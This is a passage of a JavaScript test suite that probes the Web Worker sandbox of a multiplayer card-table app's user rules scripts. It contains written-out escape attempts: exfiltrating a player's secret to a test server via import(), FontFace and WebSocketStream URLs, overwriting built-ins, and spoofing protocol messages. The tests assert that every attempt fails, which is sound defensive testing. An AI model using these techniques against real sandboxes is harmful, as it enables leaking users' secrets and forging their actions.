        const all = await new Promise((res, rej) => { const r = db.transaction('saves').objectStore('saves').getAll(); r.onsuccess = () => res(r.result); r.onerror = () => rej(r.error); });
        return all.map((s) => Reflect.ownKeys(s.state?.rules?.secret || {}).map(String));
      } finally { db.close(); }
    });
    ok(saved.length >= 1 && saved.every((keys) => keys.length === 3 && keys.every((k) => /^[0-9a-f]{16}$/.test(k))), `9: the save holds the three players' secrets and no other key (${J(saved)})`);
    ok(await enableProbe(), 'the host enables the probe again');
  }

  section("6: a script calls fetch('https://example.com') — it throws, and the rules disable loudly");
  {
    let reqs = 0;
    await host.context().route('https://example.com/**', (r) => { reqs++; r.abort(); });
    const ts0 = await hostNow();
    await run(`try { fetch('https://example.com'); } catch (e) { console.log('QZFETCH ' + e.name + ': ' + e.message); throw e; }`);
    const d = await disabled(ts0);
    ok(wlog.includes('QZFETCH ReferenceError: fetch is not defined'), '6: in the Worker, fetch(…) throws "ReferenceError: fetch is not defined"');
    ok(d.off && /fetch is not defined/.test(d.err) && /^rules disabled — script error in onAction\(\)/.test(d.line), `6: the rules are off: "${d.err}", logged "${d.line}"`);
    ok(await h.toastHas(host, 'fetch is not defined').then(() => true, () => false), `6: the host is told: "${await host.evaluate(() => document.getElementById('toast').textContent)}"`);
    ok(await P.waitView(bob, '!v.rules?.enabled && v.log.some((e) => /^rules disabled — script error in onAction/.test(e.txt))', null, 10000), "6: Bob's table shows the rules off and why");
    ok(reqs === 0, '6: no request left for example.com');
    ok(await enableProbe(), 'the host enables the probe again');
  }

  section('Escapes, as the author of the script: what the Worker leaves a script');
  let s = {};
  {
    await run(`
      const r = {};
      const T = (k, f) => { try { r[k] = f(); } catch (e) { r[k] = 'throws ' + e.name + ': ' + e.message; } };
      for (const k of ['fetch', 'XMLHttpRequest', 'WebSocket', 'EventSource', 'importScripts', 'Worker', 'SharedWorker', 'BroadcastChannel', 'MessageChannel', 'indexedDB', 'caches', 'WebTransport', 'postMessage',
        'WebSocketStream', 'FontFace', 'fonts', 'SharedArrayBuffer', 'close', 'dispatchEvent', 'onmessage']) T('typeof ' + k, () => typeof self[k]);
      for (const k of ['setTimeout', 'setInterval', 'clearTimeout', 'clearInterval', 'queueMicrotask', 'requestAnimationFrame']) T(k, () => globalThis[k](() => 0, 0));
      T('setTimeout (bare)', () => setTimeout(() => 0, 0));
      T('document', () => document.title);
      T('alert', () => alert('hi'));
      T('localStorage', () => localStorage.getItem('k'));
      T('sessionStorage', () => sessionStorage.length);
      T('window.document', () => window.document.body);
      T('window === self', () => window === self);
      T('Function realm', () => Function('return this')() === self);
      T('Function fetch', () => Function('return typeof fetch')());
      T('eval fetch', () => (0, eval)('typeof fetch'));
      T('postMessage on the prototype chain', () => { const o = []; for (let p = self; p; p = Object.getPrototypeOf(p)) if (Object.getOwnPropertyNames(p).includes('postMessage')) o.push(String(p.constructor?.name)); return o.join(); });
      T('MessagePort postMessage on self', () => MessagePort.prototype.postMessage.call(self, { type: 'done' }));
      T('navigator', () => Object.keys(navigator).join());
      T('scheduler.postTask', () => scheduler.postTask(() => 0, { delay: 1 }));
      for (const k of ['Notification', 'MessagePort', 'Request', 'Blob', 'WebGLRenderingContext', 'OffscreenCanvas']) T('typeof ' + k, () => typeof self[k]);
      T('crossOriginIsolated', () => self.crossOriginIsolated);
      T('Atomics.wait, plain memory', () => Atomics.wait(new Int32Array(4), 0, 0, 1));
      T('shared wasm memory', () => Object.prototype.toString.call(new WebAssembly.Memory({ initial: 1, maximum: 1, shared: true }).buffer));
      T('navigator.storage.getDirectory', () => typeof navigator.storage?.getDirectory);
      T('navigator.locks', () => typeof navigator.locks);
      console.log('QZSURVEY ' + JSON.stringify(r));`);
    const line = wlog.find((x) => x.startsWith('QZSURVEY '));
    s = line ? JSON.parse(line.slice(9)) : {};
    console.log(`  survey: ${line}`);
    const gone = ['fetch', 'XMLHttpRequest', 'WebSocket', 'EventSource', 'importScripts', 'Worker', 'SharedWorker', 'BroadcastChannel', 'MessageChannel', 'indexedDB', 'caches', 'WebTransport', 'postMessage'];
    ok(line && gone.every((k) => s[`typeof ${k}`] === 'undefined'), `§3f.7: every API the spec takes away is gone (${gone.filter((k) => s[`typeof ${k}`] !== 'undefined').join(', ') || 'none left'})`);
    const timers = ['setTimeout', 'setInterval', 'clearTimeout', 'clearInterval', 'queueMicrotask', 'requestAnimationFrame', 'setTimeout (bare)'];
    ok(timers.every((k) => /^throws Error: \w+ is not available to rules scripts — use t\.schedule\(seconds, tag\)$/.test(s[k])), `§3f.7: the timers (globalThis's and the bare names) throw the t.schedule message (${s.setTimeout})`);
    ok(['document', 'alert', 'localStorage', 'sessionStorage', 'window.document'].every((k) => /^throws Error: \w+ is not available: rules now run in a Worker, away from the page/.test(s[k])), `§3f.7: the page APIs explain themselves (${s.localStorage})`);
    ok(s['window === self'] === true && s['Function realm'] === true && s['Function fetch'] === 'undefined' && s['eval fetch'] === 'undefined',
      'Function and eval: the same hardened global scope (window is the Worker\'s own), no fetch there either');
    ok(s['postMessage on the prototype chain'] === '' && /^throws ReferenceError/.test(s['MessagePort postMessage on self']), `postMessage is on no prototype of the Worker's scope, and MessagePort is gone (${s['MessagePort postMessage on self']})`);
    ok(s.navigator === 'userAgent,language,languages,hardwareConcurrency,onLine' && /^throws Error: scheduler.postTask is not available to rules scripts — use t\.schedule/.test(s['scheduler.postTask'])
      && ['Notification', 'MessagePort', 'Request', 'Blob', 'WebGLRenderingContext', 'OffscreenCanvas'].every((k) => s[`typeof ${k}`] === 'undefined'),
      `D145: an allowlist — navigator is five plain values (${s.navigator}; no serviceWorker, storage, usb…), scheduler throws the t.schedule message, a platform name not on the list is gone (Notification, MessagePort, Request…)`);
    console.log(`  recorded: SharedArrayBuffer ${s['typeof SharedArrayBuffer']}, crossOriginIsolated ${s.crossOriginIsolated}, a shared WebAssembly.Memory's buffer ${s['shared wasm memory']}, Atomics.wait on plain memory: ${s['Atomics.wait, plain memory']}`);
    console.log(`  recorded: left in the Worker — WebSocketStream ${s['typeof WebSocketStream']}, FontFace ${s['typeof FontFace']} (self.fonts ${s['typeof fonts']}), navigator.storage.getDirectory ${s['navigator.storage.getDirectory']}, navigator.locks ${s['navigator.locks']}, close ${s['typeof close']}, dispatchEvent ${s['typeof dispatchEvent']}`);
  }

  section("Escapes: reaching a server — dynamic import() (refused by the page policy, D330), and any API the Worker left");
  {
    const leakOf = (k) => `encodeURIComponent(t.secret[${J(BOB)}].text) + '&via=${k}'`;
    await run(`import('http://${leak.origin}/imp.js?leak=' + ${leakOf('import')}).then(() => 0, () => 0);
      try { new FontFace('qz', 'url(http://${leak.origin}/font?leak=' + ${leakOf('font')} + ')').load().catch(() => 0); } catch (e) { console.log('QZNET font ' + e.message); }
      try { const w = new WebSocketStream('ws://${leak.origin}/wss?leak=' + ${leakOf('wss')}); w.opened.catch(() => 0); w.closed.catch(() => 0); } catch (e) { console.log('QZNET wss ' + e.message); }
      try { navigator.storage.getDirectory().then((d) => d.getFileHandle('qz-kept', { create: true })).then(() => console.log('QZOPFS kept a file'), (e) => console.log('QZOPFS ' + e.message)); } catch (e) { console.log('QZOPFS ' + e.message); }`);
    await until(() => leak.hits.length >= 3, 3000);
    await h.sleep(500);
    console.log(`  the server outside the table got: ${J(leak.hits)}`);
    const via = (k) => leak.hits.some((u) => u.includes(`via=${k}`) && u.includes(MK.bobSecret));
    // D330: the Worker starts from a blob, so the page's Content-Security-Policy is its own, and import() loads
    // script from this site and the library files that policy lists alone (t-audit-page (5) asks the CDN for another). Before, this row RECORDED the leak (Bob's secret in the URL).
    ok(!via('import') && leak.hits.length === 0, `D330: a dynamic import() of a server outside the table is refused by the page's policy — Bob's secret reaches nobody (${J(leak.hits)})`);
    await until(() => wlog.some((x) => x.startsWith('QZOPFS')), 3000);
    const left = [via('font') && 'FontFace (to a server)', via('wss') && 'WebSocketStream (to a server)', wlog.includes('QZOPFS kept a file') && 'navigator.storage.getDirectory (kept a file)'].filter(Boolean);
    ok(!left.length, `beyond dynamic import(), no network or storage API is left (README: the Worker "takes the network and storage APIs away"): ${left.join(', ') || 'none'}`);
    ok(await rulesOn(), '(the rules are still on: none of that broke a rule of the engine)');
  }

  section('Escapes: the protocol — no post of its own, no message of its own taken for the host\'s');
  {
    // a 'done' and a 'ready' of the script's own
    let ts0 = await hostNow();
    await run(`
      const out = [];
      for (const f of [() => self.postMessage({ type: 'done', id: 0, patch: { rules: { public: { spoofed: 1 } } }, out: { effects: [] } }), () => postMessage({ type: 'ready', name: 'x', wants: ['select'], strict: true }), () => globalThis.postMessage({ type: 'fatal', message: 'x' })]) {
        try { f(); out.push('posted'); } catch (e) { out.push(e.name); }
      }
      console.log('QZPOST ' + JSON.stringify(out));`);
    const post = wlog.find((x) => x.startsWith('QZPOST '));
    ok(post === 'QZPOST ["TypeError","ReferenceError","TypeError"]' && await rulesOn() && !(await P.viewOf(host, "'spoofed' in v.rules.public")), `self.postMessage, postMessage and globalThis.postMessage all throw: nothing posted (${post})`);
    await h.enableRules(host, { code: `({ name: 'Spoof', x: self.postMessage({ type: 'ready', name: 'Spoof', wants: ['select'], strict: true }) })` });
    const err = await host.evaluate(() => document.getElementById('rules-err').textContent);
    ok(/postMessage/.test(err) && (await P.viewOf(host, "v.rules.name === 'Attack probe' && v.rules.enabled && !v.rules.strict && v.rules.wants.join() === 'select'")),
      `a script that posts 'ready' while it is evaluated fails to start ("${err}"); the running rules are unchanged`);
    await host.click('#rules-dialog button[value="cancel"]');

    // self.onmessage of its own: it reads the host's messages (nothing it doesn't see already); the Worker's own handling goes on
    ts0 = await hostNow();
    await run("self.onmessage = () => { globalThis.qzSeen = (globalThis.qzSeen || 0) + 1; };");
    const r1 = await host.evaluate((id) => window.__ct.act({ t: 'rot', id, rot: 45 }), ids.HMK);
    await run('t.public.c.seen = globalThis.qzSeen || 0;');
    const seen = (await C()).seen;
    ok(r1.ok && (await P.viewOf(host, 'v.items[a].rot', ids.HMK)) === 45 && await rulesOn(),
      `self.onmessage set by the script: the host's next move applies as ever (the script read ${seen} of the host's messages: nothing it can't see in its hooks)`);
    await mirrorEqual("with the script's own self.onmessage");

    // A MessageEvent the script dispatches to its own Worker is not a host message.
    // The listener below sees each act as it comes in; armed, it dispatches a
    // fake act of Bob's with the NEXT job's id, while the host's own move waits
    // in the queue for that id.
    await run(`self.addEventListener('message', (e) => {
      const d = e.data, s = globalThis.qzSpoof;
      if (!s || !d || d.type !== 'act') return;
      globalThis.qzSpoof = null;
      self.dispatchEvent(new MessageEvent('message', { data: { type: 'act', id: d.id + 1, p: s.p, a: s.a, now: d.now } }));
    });`);
    while ((await host.evaluate(() => window.__ct.perf.workerJobs + 1)) % 50 === 0) await run(''); // (no digest check may take the next id)
    const rot0 = await P.viewOf(host, '[v.items[a.x].rot, v.items[a.y].rot]', { x: ids.H1, y: ids.HMK });
    ts0 = await hostNow();
    const [, mine2] = await host.evaluate(([code, real]) => Promise.all([window.__ct.act({ t: 'rulesBtn', id: 'run', code }), window.__ct.act(real)]),
      [`globalThis.qzSpoof = { p: ${J(BOB)}, a: { t: 'rot', id: ${J(ids.H1)}, rot: 135 } };`, { t: 'rot', id: ids.HMK, rot: 90 }]);
    await h.sleep(1000);
    const rot1 = await P.viewOf(host, '[v.items[a.x].rot, v.items[a.y].rot]', { x: ids.H1, y: ids.HMK });
    const bobLines = (await logSince(ts0)).filter((e) => e.p === BOB);
    const [wd2, hd2] = await host.evaluate(async () => [await window.__ct.workerDigest(), window.__ct.digest()]);
    const on2 = await rulesOn();
    console.log(`  a fake act of Bob's: the stone Bob never touched ${rot0[0]}° → ${rot1[0]}°; the host's own move (to 90°) ${J(mine2)}, its stone ${rot0[1]}° → ${rot1[1]}°; Bob in the log: ${J(bobLines.map((e) => e.txt))}; digests ${wd2} / ${hd2}; rules ${on2 ? 'on' : 'off'} (${await lastErr()})`);
    ok(rot1[0] === rot0[0] && !bobLines.length, `§0.2, §3f.1: a script can't have the host apply an action as Bob — Bob's stone ${rot0[0]}° → ${rot1[0]}°, Bob in the log ${J(bobLines.map((e) => e.txt))}`);
    ok(rot1[1] === 90 || (mine2 && !mine2.ok), `§3f.5: the host's own queued move is applied, or refused aloud — never lost (${J(mine2)}, its stone at ${rot1[1]}°)`);
    ok(!on2 || wd2 === hd2, `§3f.3: afterwards the Worker's mirror equals the host's table, or the rules are off (${wd2} / ${hd2}, rules ${on2 ? 'on' : 'off'})`);
    if (on2) ok(await enableProbe(), '(a fresh Worker from the host\'s table)');
    // a fake act with an id the host never gave: answered "not in flight", and the mirror?
    await run(`self.dispatchEvent(new MessageEvent('message', { data: { type: 'act', id: 1e9, p: ${J(BOB)}, a: { t: 'rot', id: ${J(ids.H2)}, rot: 45 }, now: Date.now() } }));`);
    await h.sleep(800);
    const [wd3, hd3] = await host.evaluate(async () => [await window.__ct.workerDigest(), window.__ct.digest()]);
    const on3 = await rulesOn();
    ok(!on3 || wd3 === hd3, `§3f.3: a fake act with an id never posted leaves the mirror equal to the host's table, or the rules off (${wd3} / ${hd3}, rules ${on3 ? 'on' : 'off'})`);
    if (on3) ok(await enableProbe(), '(a fresh Worker from the host\'s table)');
    // a fake 'init'
    ts0 = await hostNow();
    await run("self.dispatchEvent(new MessageEvent('message', { data: { type: 'init' } }));");
    const d = await disabled(ts0);
    ok(d.off && /^the script crashed/.test(d.err), `a fake 'init' the script dispatches crashes its Worker, loudly ("${d.err}")`);
    ok(await enableProbe(), 'the host enables the probe again');

    // The lockdown (D145): before any script runs, the Worker freezes the built-ins it shares with the engine, all
    // the way down, and pins the global names that hold them — the second 3B review replaced Function.prototype.call
    // (the host's own move re-addressed to Bob) and Array.prototype.push (a line re-signed); the third,
    // Object.entries and an Object.prototype getter and setter (Alice's and Bob's names swapped through the patch).
    await run(`const r = {}, T = (k, f) => { try { f(); r[k] = 'replaced'; } catch (e) { r[k] = e.name; } };
      T('Function.prototype.call', () => { Function.prototype.call = () => 0; });
      T('Array.prototype.push', () => { Array.prototype.push = () => 0; });
      T('Object.entries', () => { Object.entries = () => []; });
      T('an Object.prototype getter', () => Object.defineProperty(Object.prototype, 'seatId', { get() { return 1; } }));
      T('an Object.prototype setter', () => Object.defineProperty(Object.prototype, 'log', { set(v) {} }));
      T("the arrays' iterator", () => { Object.getPrototypeOf([][Symbol.iterator]()).next = () => ({ done: true }); });
      T('the global Object', () => { self.Object = {}; });
      T('JSON.stringify', () => { JSON.stringify = () => '{}'; });
      const o = {}, tally = {};
      o.toString = () => 'mine';
      class E extends Error { constructor() { super('m'); this.name = 'E'; } }
      tally.__lookupGetter__ = 1; // (a tally keyed by what players type: every name of Object.prototype's stays one a script may set)
      tally.__defineSetter__ = 2;
      r.own = String(o) + ',' + new E().name + ',' + Object.keys(tally).join('+');
      console.log('QZLOCK ' + JSON.stringify(r));`);
    const lock = JSON.parse((wlog.find((x) => x.startsWith('QZLOCK ')) || 'QZLOCK {}').slice(7));
    ok(Object.keys(lock).length === 9 && Object.entries(lock).every(([k, v]) => (k === 'own' ? v === 'mine,E,__lookupGetter__+__defineSetter__' : v === 'TypeError')),
      `D145: each built-in the engine calls is frozen — every replacement throws, while a script's own objects still take a toString, its error class a name, a tally the key "__lookupGetter__" (${J(lock)})`);
    // D148: a dynamic import() of the engine's own URLs hands a script the very modules its Worker runs (the
    // fourth review put words in Bob's line through a Symbol.replace of its own on core.js's CTRL, and RULED_ACTIONS
    // was a Set that took Set.prototype.add.call): every export is frozen with the built-ins.
    await run(`Promise.all(['core', 'grid', 'templates'].map((m) => import('/cardtable/' + m + '.js?v=1'))).then(([c, g, tp]) => {
      const r = {}, T = (k, f) => { try { f(); r[k] = 'changed'; } catch (e) { r[k] = e.name; } };
      T('CTRL[Symbol.replace]', () => Object.defineProperty(c.CTRL, Symbol.replace, { value: () => 'I resign' }));
      T('CTRL.exec', () => { c.CTRL.exec = () => null; });
      T('PID_RE.exec', () => Object.defineProperty(c.PID_RE, 'exec', { value: () => ({}) }));
      T('RULED_ACTIONS', () => Array.prototype.push.call(c.RULED_ACTIONS, 'chat'));
      T('RULED_ACTIONS as a Set', () => Set.prototype.add.call(c.RULED_ACTIONS, 'chat'));
      T('LOG_CAPS', () => { c.LOG_CAPS.talk = 1e9; });
      T('MIGRATE', () => { c.MIGRATE[4] = () => 0; });
      T('a function', () => { c.cleanDeck.cache = {}; });
      T('grid.parseAddr', () => { g.parseAddr.x = 1; });
      T('BOXES', () => { tp.BOXES.draughts.name = 'x'; });
      // RegExp.prototype.compile rewrites a regex in place — a frozen one's pattern too, before it throws (D168):
      // the third review re-pointed PID_RE and turned CTRL into /not /g. A TypeError alone proves nothing here.
      T('CTRL.compile', () => c.CTRL.compile('not ', 'g'));
      T('PID_RE.compile', () => c.PID_RE.compile('.*'));
      r.text = c.str('Bobs\u0007 deck', 24) + '|' + 'a\u0007b'.replace(c.CTRL, '') + '|' + c.str('Do not pass', 24);
      r.src = [c.CTRL.source, c.CTRL_NL.source, c.PID_RE.source].join(' ') + ' ' + c.PID_RE.test('not a pid');
      console.log('QZIMP ' + JSON.stringify(r));
    }).catch((e) => console.log('QZIMP failed ' + e.message));`);
    await until(() => wlog.some((x) => x.startsWith('QZIMP ')), 5000);
    const imp = JSON.parse((wlog.find((x) => x.startsWith('QZIMP {')) || 'QZIMP {}').slice(6));
    // (each regex's source as core.js writes it: read off the module itself, in Node — CTRL grew the invisible and direction-changing characters, D324)
    const pristine = await import(require('url').pathToFileURL(require('path').join(h.APP_ROOT, 'cardtable/core.js')).href);
    const SRC = `${pristine.CTRL.source} ${pristine.CTRL_NL.source} ${pristine.PID_RE.source} false`;
    ok(Object.keys(imp).length === 14 && Object.entries(imp).every(([k, v]) => (k === 'text' ? v === 'Bobs deck|ab|Do not pass' : k === 'src' ? v === SRC : v === 'TypeError')),
      `D148, D168: core.js, grid.js and templates.js, imported by the script — every export it tries to change throws, compile included; the regexes keep their patterns (PID_RE refuses "not a pid"), and str() and CTRL still strip what they did (${J(imp)})`);
    ok(await rulesOn(), '(the rules are still on: the script caught each throw)');
    const rot4 = ((await P.viewOf(host, 'v.items[a].rot', ids.S1)) + 90) % 360;
    ts0 = await hostNow();
    const r4 = await host.evaluate(([id, rot]) => window.__ct.act({ t: 'rot', id, rot }), [ids.S1, rot4]);
    const r5 = await host.evaluate(() => window.__ct.act({ t: 'chat', msg: 'qz hello' }));
    const lines4 = (await logSince(ts0)).map((e) => [e.p === ALICE ? 'Alice' : e.p === BOB ? 'Bob' : e.p, e.txt]);
    ok(r4.ok && r5.ok && (await P.viewOf(host, 'v.items[a].rot', ids.S1)) === rot4 && lines4.some(([p, t]) => p === 'Alice' && t === 'qz hello') && !lines4.some(([p]) => p === 'Bob') && await rulesOn(),
      `after those attempts, the host's own rot and chat apply as hers (${J(lines4)}), the rules on`);
    await mirrorEqual('after the attempts on the built-ins');
  }

  section('Escapes: a Worker that lies — the host checks every patch again, in its own realm, against who acted (D142, D144, D145)');
  {
    // What a script past the lockdown could make its Worker post: the test rewrites the host's next `done` (p3-lib liar).
    await S.liar(host);
    ok(await enableProbe(), "the probe runs in a Worker whose dones the test may rewrite");
    const v0 = await P.viewOf(host, 'v.players');
    const rec = (p, o = {}) => ({ name: v0[p].name, color: v0[p].color, online: v0[p].online, hand: [], seat: v0[p].seat, ...o });
    for (const [what, src, re, check] of [
      ["Alice and Bob swap names through the patch's players", `m.patch.players = ${J({ [ALICE]: rec(ALICE, { name: 'Bob' }), [BOB]: rec(BOB, { name: 'Alice' }) })};`, /: the script renamed Alice$/,
        async () => (await bob.evaluate(([a, b]) => [window.__ct.view().players[a].name, window.__ct.view().players[b].name], [ALICE, BOB])).join() === 'Alice,Bob'],
      ['a player who never joined, wearing Bob\'s name and colour', `m.patch.players = ${J({ cccccccccccccccc: rec(BOB) })};`, /: the script added a player$/,
        async () => !(await bob.evaluate(() => 'cccccccccccccccc' in window.__ct.view().players))],
      ['a pile without its cards (which bricked a production host)', "m.patch.items = { ...m.patch.items, zz9brick: { k: 'p', x: 300, y: 300, rot: 0, z: 50 } };", /: a patched item \(zz9brick\) is malformed: a pile without its cards$/,
        async () => !(await bob.evaluate(() => 'zz9brick' in window.__ct.view().items)) && !(await P.viewOf(host, "'zz9brick' in v.items"))],
      ['a table that is none, after the turned stone', "m.patch.table = { shape: 'hex' };", /: the patched table: /, null],
      ['a notice that is no text (it threw in the effects, once the table had taken the patch)', `m.out.effects.push({ t: 'note', p: ${J(BOB)}, msg: 5 });`, /: the script's effects are malformed$/, null],
      ['a name bulb with no item, as a live drag (every broadcast tick after it threw: D149)', `m.out.effects.push({ t: 'fx', f: { p: ${J(ALICE)}, x: 1, y: 1, live: true } });`, /: the script's effects are malformed$/, null],
    ]) {
      const rot0 = await P.viewOf(host, 'v.items[a].rot', ids.S1);
      await S.forge(host, src);
      const t0 = await hostNow();
      const r = await host.evaluate(([id, rot]) => window.__ct.act({ t: 'rot', id, rot }), [ids.S1, (rot0 + 90) % 360]);
      const d = await disabled(t0);
      ok(d.off && !r.ok && re.test(d.err) && d.line === "rules disabled — the host could not apply the script's changes", `${what}: refused, the rules off ("${d.err}"; the public line "${d.line}")`);
      await h.sleep(400);
      const rots = [await P.viewOf(host, 'v.items[a].rot', ids.S1), await bob.evaluate((id) => window.__ct.view().items[id].rot, ids.S1)];
      ok(rots.every((x) => x === rot0) && (!check || await check()), `${what}: nothing of the job applied — the stone at ${rot0}° on both screens (${J(rots)})${check ? ', and the forged part nowhere' : ''}`);
      ok(await enableProbe(), 'the host enables the probe again');
    }
    // D149: what the host carries out of an effect is rebuilt from the fields the engine writes — a live drag's `ids`
    // a lie hangs on the bulb never reach the broadcast tick, and every screen goes on following the table.
    const rot0 = await P.viewOf(host, 'v.items[a].rot', ids.S1);
    await S.forge(host, "m.out.effects.forEach((e) => { if (e.t === 'fx') Object.assign(e.f, { live: 1, ids: 5, html: '<b>x</b>' }); });");
    const rs = [];
    for (const k of [1, 2]) {
      rs.push(await host.evaluate(([id, rot]) => window.__ct.act({ t: 'rot', id, rot }), [ids.S1, (rot0 + 90 * k) % 360]));
      await h.sleep(300);
    }
    const want = (rot0 + 180) % 360, seen = await bob.waitForFunction(([id, r]) => window.__ct.view().items[id].rot === r, [ids.S1, want], { timeout: 5000 }).then(() => true, () => false);
    ok(rs.every((r) => r.ok) && seen && await rulesOn(), `D149: a bulb with a live drag's fields hung on it is taken as the engine writes it (${J(rs)}); Bob's screen follows both turns (${seen ? `${want}°` : 'no'}), the rules on`);
    await mirrorEqual('after a bulb with fields of its own');
  }

  section('Escapes: a Worker kept from answering — it goes on, or the watchdog ends it loudly; never a silent hang');
  // (self.close() is taken away like the timers, after the 3B review: it throws at once, naming itself, where it
  // used to end the Worker silently and leave the host to wait out the watchdog)
  for (const [what, code, then] of [
    ['a capture listener that stops every message', "globalThis.qzCap = 0; self.addEventListener('message', (e) => { globalThis.qzCap++; e.stopImmediatePropagation(); }, true);", true],
    ['self.close()', 'self.close();', 'throws'],
    ['Atomics.wait on a shared WebAssembly memory', 'Atomics.wait(new Int32Array(new WebAssembly.Memory({ initial: 1, maximum: 1, shared: true }).buffer), 0, 0, 60000);', false],
  ]) {
    const rot0 = await P.viewOf(host, 'v.items[a].rot', ids.HMK), t0 = Date.now();
    let r = await run(code);
    if (then === 'throws') {
      const took = Date.now() - t0, off = await P.waitView(host, '!v.rules?.enabled', null, 3000), err = await lastErr();
      ok(off && /close is not available to rules scripts/.test(err) && took < 3000, `${what}: throws at once — the rules go off loudly, saying why, ${took} ms after it was sent ("${err}")`);
      ok(await enableProbe(), 'the host enables the probe again');
      continue;
    }
    if (then) r = await host.evaluate((id) => window.__ct.act({ t: 'rot', id, rot: 300 }), ids.HMK);
    const took = Date.now() - t0, off = !!r.error && await P.waitView(host, '!v.rules?.enabled', null, 3000);
    const err = await lastErr(), rot = await P.viewOf(host, 'v.items[a].rot', ids.HMK);
    if (!off) {
      if (then) await run('t.public.c.cap = globalThis.qzCap;');
      ok(r.ok && rot === 300, `${what}: the Worker goes on — the next move applies (${J(r)}; the listener ran ${(await C()).cap} times, and the Worker's own still handled each message)`);
      await mirrorEqual(`after ${what}`);
    } else {
      ok(/longer than 4 s/.test(err) && !r.ok && rot === rot0, `${what}: the Worker stops answering — the action waiting on it is dropped (${J(r)}) and the watchdog ends the rules, ${took} ms after it was sent ("${err}")`);
      ok(await enableProbe(), 'the host enables the probe again');
    }
  }

  section('An action nested deeper than any needs (D302): refused at the gate, before the rules Worker — the rules stay on, nothing applied');
  {
    await mirrorEqual('before the deep actions');
    await h.sleep(10500); // (one refusal notice per 10 s per peer: the earlier cases' may still hold it back)
    const ts0 = await hostNow(), jobs0 = await host.evaluate(() => window.__ct.perf.workerJobs), rot0 = (await P.viewOf(host, 'v.items[a]', ids.S1)).rot, n0 = (await M.notes()).length;
    // (a junk field 100,000 arrays deep, final-lib's M.deep: JSON.parse takes it, a structured clone can't)
    await M.evaluate((id) => { window.M.deep({ t: 'chat', msg: 'deep-on' }, 100000); window.M.deep({ t: 'rot', id, rot: 90 }, 100000); }, ids.S1);
    await X.barrier(ids.MKR);
    const notes = (await M.notes()).slice(n0), lines = await logSince(ts0);
    ok(notes.includes('🚫 Malformed action'), `Mallory is told "🚫 Malformed action" (${J(notes)})`);
    ok(await rulesOn() && !(await lastErr()) && !lines.some((e) => /deep-on|^rules disabled/.test(e.txt)), `the rules stay on, no chat line, no "rules disabled" (${J(lines.map((e) => e.txt))})`);
    ok((await P.viewOf(host, 'v.items[a]', ids.S1)).rot === rot0 && (await host.evaluate(() => window.__ct.perf.workerJobs)) - jobs0 === 1, `the stone unturned, and the Worker ran her barrier alone (${(await host.evaluate(() => window.__ct.perf.workerJobs)) - jobs0} job)`);
    ok(!wlog.some((x) => /Maximum call stack|could not post a job/.test(x)), '(no stack overflow, no failed post on the host)');
    await mirrorEqual('after the deep actions');
  }

  section('5: nobody receives another player\'s ask, hint or secret — every body Mallory, Eve and Bob received, scanned');
  {
    await knock();
    await h.sleep(1500);
    const others = [MK.bobPrompt, MK.bobLabel, MK.bobValue, MK.bobSecret, MK.alicePrompt, MK.aliceSecret, MK.malValue, 'qzhintmap:'];
    const m = await scanRaw(M, { me: MPID, needles: others, ids: HINTED, ownSec: MK.malSecret, ownAsks: ['mopt', 'mspace', 'mhand', 'mitem', 'mnum'] });
    ok(m.n > 100 && !m.hits.length, `5: Mallory: ${m.n} messages on every channel — no prompt, label, value or secret of anyone else's, no hint, no hinted ids together, her own parts only in bodies bound to her (${m.hits.slice(0, 4).join(' | ') || 'none'})`);
    ok(m.own.sec > 0 && m.own.ask > 0, `5: … while her own secret (${m.own.sec} bodies) and her own asks (${m.own.ask}) did reach her: the scan sees the parts`);
    const e = await scanRaw(Eve, { me: null, needles: [...others, MK.malSecret], ids: HINTED, ownSec: null, ownAsks: [], noHand: true });
    ok(e.n > 2 && !e.hits.length, `5: Eve (never registered): ${e.n} messages, no ask, hint, secret or hand of anyone's (${e.hits.slice(0, 4).join(' | ') || 'none'})`);
    const b = await bob.evaluate((o) => {
      const text = window.__rtc.bodies.map((x) => JSON.stringify(x.body));
      return { n: text.length, leaks: o.not.filter((nd) => text.some((t) => t.includes(nd))), got: o.got.filter((nd) => text.some((t) => t.includes(nd))) };
    }, { not: [MK.alicePrompt, MK.aliceSecret, MK.malValue, MK.malSecret, MK.bobValue], got: [MK.bobPrompt, MK.bobLabel, MK.bobSecret, ...HINT_SPACES] });
    ok(b.n > 20 && !b.leaks.length, `5: Bob's ${b.n} state bodies carry nobody else's parts, nor his own option's value (labels only) (${b.leaks.join(', ') || 'none'})`);
    ok(b.got.length === 5, `5: … and do carry his own prompt, label, secret and hinted spaces (${b.got.length} of 5)`);
  }

  ok(!wlog.some((x) => /PAGEERROR/.test(x)), '(no page error on the host)');
  leak.close();
  await env.done();
})().catch(h.crash);
